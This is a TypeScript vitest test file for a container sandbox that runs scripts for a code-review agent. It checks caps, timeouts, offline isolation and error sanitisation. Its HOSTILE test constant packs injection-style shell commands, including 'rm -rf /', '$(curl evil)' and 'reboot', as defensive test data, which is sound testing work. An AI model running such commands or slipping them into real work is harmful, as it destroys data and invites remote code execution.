/* eslint-disable @typescript-eslint/require-await -- fakes of async platform APIs */
import { env } from 'cloudflare:workers';
import { afterEach, describe, expect, it, vi } from 'vitest';
import type { AgentsEnv } from '../src/env.js';
import {
  runInContainer,
  SANDBOX_CALL_DEADLINE_MS,
  SANDBOX_COMMAND,
  SANDBOX_ENV,
  SANDBOX_HARD_DEADLINE_MS,
  SANDBOX_MAX_CALLS,
  SANDBOX_OUTPUT_BYTES,
  SANDBOX_SCRIPT_BYTES,
  SANDBOX_TIMEOUT_SECONDS,
  SandboxError,
  sandboxRunner,
} from '../src/agents/cheatsheet-review/sandbox.js';
import type { RunSandbox } from '../src/agents/cheatsheet-review/run-sandbox.js';
import type { SandboxContainer } from '../src/agents/cheatsheet-review/sandbox.js';
import { fakeSandboxRunner } from './helpers/sandbox.js';

const testEnv = env as AgentsEnv;
/** A script that would do damage if it ever reached a command line. */
const HOSTILE = `echo "$(id)"; '; rm -rf / #\n$(curl evil) \`reboot\``;

/** A stream of `s` in chunks of 4 KiB, then closed. */
function streamOf(s: string): ReadableStream<Uint8Array> {
  const all = new TextEncoder().encode(s);
  let at = 0;
  return new ReadableStream({
    pull(c) {
      if (at >= all.byteLength) c.close();
      else c.enqueue(all.slice(at, (at += 4096)));
    },
  });
}

/** A stream that never ends: a background process writing to the pipe forever. */
function endless(onPull: () => void): ReadableStream<Uint8Array> {
  return new ReadableStream({
    pull(c) {
      onPull();
      c.enqueue(new Uint8Array(4096).fill(0x61));
    },
  });
}

const never = () => new ReadableStream<Uint8Array>();

/** A stream with no data whose pending read rejects when its reader is cancelled. */
function cancelRejects(): ReadableStream<Uint8Array> {
  let fail: (err: Error) => void = () => undefined;
  return {
    getReader: () => ({
      read: () =>
        new Promise((_, reject) => {
          fail = reject;
        }),
      cancel: async () => {
        fail(new Error('Stream was cancelled.'));
      },
    }),
  } as unknown as ReadableStream<Uint8Array>;
}

interface FakeOptions {
  running?: boolean;
  images?: Record<string, string>;
  /** Readiness probes that fail before one succeeds. */
  notReady?: number;
  output?:
    | { stdout?: string; stderr?: string; exitCode: number }
    | 'hang'
    | 'endless'
    | 'throw'
    /**
     * Endless output, and the container is gone after a kill: `kill` and `exitCode` reject, and
     * stderr's pending read rejects once cancelled (as on a real container).
     */
    | 'gone';
}

function fakeContainer(o: FakeOptions = {}) {
  const calls = {
    start: [] as ContainerStartupOptions[],
    exec: [] as { cmd: string[]; options: ContainerExecOptions | undefined }[],
    destroyed: 0,
    killed: 0,
    /** Chunks the endless stream produced. */
    pulled: 0,
    written: [] as { path: string; content: unknown }[],
  };
  let probes = 0;
  const container: SandboxContainer = {
    running: o.running ?? false,
    images: o.images ?? { base: 'registry/sandbox@sha256:abc' },
    start(options) {
      if (options !== undefined) calls.start.push(options);
    },
    async exec(cmd, options) {
      calls.exec.push({ cmd, options });
      if (cmd[0] === '/bin/true') {
        probes += 1;
        if (probes <= (o.notReady ?? 0)) throw new Error('not ready');
        return { exitCode: Promise.resolve(0) } as unknown as ExecProcess;
      }
      const out = o.output ?? { stdout: 'ok\n', exitCode: 0 };
      if (out === 'throw') throw new Error(`platform error quoting ${HOSTILE}`);
      let killed: (code: number) => void = () => undefined;
      let lost: (err: Error) => void = () => undefined;
      const exitCode =
        typeof out === 'string'
          ? new Promise<number>((resolve, reject) => {
              killed = resolve;
              lost = reject;
            })
          : Promise.resolve(out.exitCode);
      return {
        exitCode,
        kill: (signal?: number) => {
          calls.killed += 1;
          if (out !== 'gone') {
            killed(128 + (signal ?? 15));
            return;
          }
          lost(new Error('init process is not running'));
          return Promise.reject(new Error('init process is not running'));
        },
        stdout:
          out === 'hang'
            ? never()
            : out === 'endless' || out === 'gone'
              ? endless(() => (calls.pulled += 1))
              : streamOf(out.stdout ?? ''),
        stderr:
          out === 'gone'
            ? cancelRejects()
            : typeof out === 'string'
              ? never()
              : streamOf(out.stderr ?? ''),
      } as unknown as ExecProcess;
    },
    async destroy() {
      calls.destroyed += 1;
    },
  };
  const files = {
    async writeFile(path: string, content: unknown) {
      calls.written.push({ path, content });
    },
  };
  return { container, files, calls };
}

/** `now` that advances by `step` ms per call: start, then end of the script. */
function clock(step: number): () => number {
  let t = 0;
  return () => (t += step);
}
const deps = { now: clock(10), sleep: async () => undefined };

afterEach(() => {
  vi.useRealTimers();
});

describe('sandbox caps (#161 item 6)', () => {
  it('are the agreed values', () => {
    expect(SANDBOX_TIMEOUT_SECONDS).toBe(60);
    expect(SANDBOX_OUTPUT_BYTES).toBe(16_384);
    expect(SANDBOX_MAX_CALLS).toBe(8);
    expect(SANDBOX_SCRIPT_BYTES).toBe(16_384);
    expect(SANDBOX_HARD_DEADLINE_MS).toBeGreaterThan(SANDBOX_TIMEOUT_SECONDS * 1000);
  });

  it('run the script from a fixed command with the timeout and output caps', () => {
    expect(SANDBOX_COMMAND.slice(0, 2)).toEqual(['/bin/bash', '-c']);
    const body = SANDBOX_COMMAND[2] ?? '';
    expect(body).toContain(
      'timeout --kill-after=5 60 setpriv --reuid=10001 --regid=10001 --clear-groups --no-new-privs /bin/bash /workspace/run.sh </dev/null',
    );
    expect(body).toContain(`head -c ${SANDBOX_OUTPUT_BYTES + 1} /tmp/run.out`);
    expect(body).toContain(`head -c ${SANDBOX_OUTPUT_BYTES + 1} /tmp/run.err >&2`);
  });
});

describe('runInContainer', () => {
  it('starts a fresh container offline, writes the script as data and destroys it', async () => {
    const { container, files, calls } = fakeContainer();
    const r = await runInContainer(container, files, HOSTILE, deps);
    expect(r).toEqual({
      exitCode: 0,
      stdout: 'ok\n',
      stderr: '',
      timedOut: false,
      truncated: false,
    });
    expect(calls.start).toEqual([
      { image: 'registry/sandbox@sha256:abc', enableInternet: false, instance: 'basic' },
    ]);
    // The script is file content, never part of any command or env.
    expect(calls.written).toEqual([{ path: '/workspace/run.sh', content: HOSTILE }]);
    const run = calls.exec.filter((e) => e.cmd[0] !== '/bin/true');
    expect(run).toHaveLength(1);
    expect(run[0]?.cmd).toEqual([...SANDBOX_COMMAND]);
    expect(run[0]?.options).toEqual({
      cwd: '/workspace',
      env: { ...SANDBOX_ENV },
      stdout: 'pipe',
      stderr: 'pipe',
    });
    for (const e of calls.exec) {
      expect(e.cmd.join(' ')).not.toContain('evil');
      expect(JSON.stringify(e.options ?? {})).not.toContain('evil');
    }
    expect(calls.destroyed).toBe(1);
  });

  it('waits for the container to accept commands before writing', async () => {
    const { container, files, calls } = fakeContainer({ notReady: 3 });
    const sleeps: number[] = [];
    await runInContainer(container, files, 'true', {
      now: clock(1),
      sleep: async (ms) => {
        sleeps.push(ms);
      },
    });
    expect(sleeps).toHaveLength(3);
    expect(calls.written).toHaveLength(1);
  });

  it('gives up when the container never gets ready, and destroys it', async () => {
    const { container, files, calls } = fakeContainer({ notReady: 1_000 });
    await expect(runInContainer(container, files, 'true', deps)).rejects.toMatchObject({
      code: 'sandbox_unavailable',
    });
    expect(calls.written).toEqual([]);
    expect(calls.destroyed).toBe(1);
  });

  it('refuses a container that is already running (it would carry state)', async () => {
    const { container, files, calls } = fakeContainer({ running: true });
    await expect(runInContainer(container, files, 'true', deps)).rejects.toMatchObject({
      code: 'sandbox_reused',
    });
    expect(calls.start).toEqual([]);
    expect(calls.exec).toEqual([]);
  });

  it('refuses when the image is not configured', async () => {
    const { container, files } = fakeContainer({ images: {} });
    await expect(runInContainer(container, files, 'true', deps)).rejects.toMatchObject({
      code: 'sandbox_unconfigured',
    });
  });

  it('cuts each stream at the cap and reports it', async () => {
    const big = 'a'.repeat(SANDBOX_OUTPUT_BYTES + 1);
    const { container, files } = fakeContainer({
      output: { stdout: big, stderr: 'warn', exitCode: 3 },
    });
    const r = await runInContainer(container, files, 'true', deps);
    expect(r.stdout).toHaveLength(SANDBOX_OUTPUT_BYTES);
    expect(r.stderr).toBe('warn');
    expect(r.truncated).toBe(true);
    expect(r.exitCode).toBe(3);
    expect(r.timedOut).toBe(false);
  });

  it('cuts an endless stream at the cap, kills the process and destroys the container', async () => {
    const { container, files, calls } = fakeContainer({ output: 'endless' });
    const r = await runInContainer(container, files, 'true', deps);
    expect(r.stdout).toHaveLength(SANDBOX_OUTPUT_BYTES);
    expect(r.stderr).toBe('');
    expect(r.truncated).toBe(true);
    expect(r.exitCode).toBe(137);
    expect(r.timedOut).toBe(false);
    expect(calls.killed).toBe(1);
    // Reading stopped at the cap: at most one chunk past it, plus the stream's own read-ahead.
    expect(calls.pulled).toBeLessThanOrEqual(SANDBOX_OUTPUT_BYTES / 4096 + 2);
    expect(calls.destroyed).toBe(1);
  });

  it('returns the capped output when the container is gone after the kill (kill, exitCode and the other read reject)', async () => {
    const { container, files, calls } = fakeContainer({ output: 'gone' });
    const r = await runInContainer(container, files, 'yes AAAA | head -c 200000', deps);
    expect(r).toMatchObject({ exitCode: null, stderr: '', truncated: true, timedOut: false });
    expect(r.stdout).toHaveLength(SANDBOX_OUTPUT_BYTES);
    expect(calls.killed).toBe(1);
    expect(calls.destroyed).toBe(1);
  });

  it('reports a timeout from exit status 124, and 137 only once the time is up', async () => {
    const t = fakeContainer({ output: { exitCode: 124 } });
    expect((await runInContainer(t.container, t.files, 'sleep 99', deps)).timedOut).toBe(true);
    const late = fakeContainer({ output: { exitCode: 137 } });
    const r = await runInContainer(late.container, late.files, 'sleep 99', {
      ...deps,
      now: clock(SANDBOX_TIMEOUT_SECONDS * 1000),
    });
    expect(r.timedOut).toBe(true);
    // Killed early (e.g. out of memory) is not a timeout.
    const oom = fakeContainer({ output: { exitCode: 137 } });
    expect((await runInContainer(oom.container, oom.files, 'x', deps)).timedOut).toBe(false);
  });

  it('gives up at the hard deadline, kills the process and destroys the container', async () => {
    vi.useFakeTimers();
    const { container, files, calls } = fakeContainer({ output: 'hang' });
    const p = runInContainer(container, files, 'true', deps);
    await vi.advanceTimersByTimeAsync(SANDBOX_HARD_DEADLINE_MS);
    expect(await p).toEqual({
      exitCode: null,
      stdout: '',
      stderr: '',
      timedOut: true,
      truncated: false,
    });
    expect(calls.killed).toBe(1);
    expect(calls.destroyed).toBe(1);
  });

  it('turns a platform error into a code with no text from it', async () => {
    const { container, files, calls } = fakeContainer({ output: 'throw' });
    const err: unknown = await runInContainer(container, files, HOSTILE, deps).catch(
      (e: unknown) => e,
    );
    expect(err).toBeInstanceOf(SandboxError);
    expect((err as SandboxError).message).toBe('sandbox_failed');
    expect(calls.destroyed).toBe(1);
  });
});

describe('sandboxRunner', () => {
  function fakeNamespace(run: (script: string) => Promise<unknown>) {
    const ids: string[] = [];
    let n = 0;
    const ns = {
      newUniqueId: () => ({ toString: () => `id-${++n}` }),
      get: (id: { toString(): string }) => {
        ids.push(id.toString());
        return { run };
      },
    };
    return { ns: ns as unknown as DurableObjectNamespace<RunSandbox>, ids };
  }

  it('uses a new Durable Object (so a new container) for every call', async () => {
    const seen: string[] = [];
    const { ns, ids } = fakeNamespace(async (s) => {
      seen.push(s);
      return { exitCode: 0, stdout: '', stderr: '', timedOut: false, truncated: false };
    });
    const runner = sandboxRunner(ns);
    await runner.run('git --version');
    await runner.run(HOSTILE);
    expect(ids).toEqual(['id-1', 'id-2']);
    expect(seen).toEqual(['git --version', HOSTILE]);
  });

  it('refuses a script over the size cap without starting anything', async () => {
    const { ns, ids } = fakeNamespace(async () => ({}));
    await expect(sandboxRunner(ns).run('x'.repeat(SANDBOX_SCRIPT_BYTES + 1))).rejects.toMatchObject(
      { code: 'script_too_large' },
    );
    expect(ids).toEqual([]);
  });

  it('keeps known error codes and drops any other error text', async () => {
    const known = fakeNamespace(async () => {
      throw new Error('sandbox_unavailable');
    });
    await expect(sandboxRunner(known.ns).run('x')).rejects.toMatchObject({
      code: 'sandbox_unavailable',
    });
    const other = fakeNamespace(async () => {
      throw new Error(`output: ${HOSTILE}`);
    });
    const err = (await sandboxRunner(other.ns)
      .run('x')
      .catch((e: unknown) => e)) as SandboxError;
    expect(err.code).toBe('sandbox_failed');
    expect(err.message).toBe('sandbox_failed');
  });

  it('gives up on a call that never returns (cold start, probe or write hang) as sandbox_unavailable', async () => {
    vi.useFakeTimers();
    const { ns } = fakeNamespace(() => new Promise(() => undefined));
    const p = sandboxRunner(ns)
      .run('true')
      .catch((e: unknown) => e);
    await vi.advanceTimersByTimeAsync(SANDBOX_CALL_DEADLINE_MS);
    expect(await p).toMatchObject({ code: 'sandbox_unavailable' });
  });

  it('reaches RunSandbox over RPC; with no container bound it fails closed', async () => {
    const ns = testEnv.RUN_SANDBOX;
    if (ns === undefined) throw new Error('RUN_SANDBOX is bound in vitest.config.ts');
    await expect(sandboxRunner(ns).run('echo hi')).rejects.toMatchObject({
      code: 'sandbox_unconfigured',
    });
  });
});

describe('fakeSandboxRunner', () => {
  it('records scripts and answers from the given function', async () => {
    const fake = fakeSandboxRunner((s) => ({
      exitCode: 1,
      stdout: s.length.toString(),
      stderr: '',
      timedOut: false,
      truncated: false,
    }));
    expect((await fake.run('abc')).stdout).toBe('3');
    expect(fake.scripts).toEqual(['abc']);
  });
});
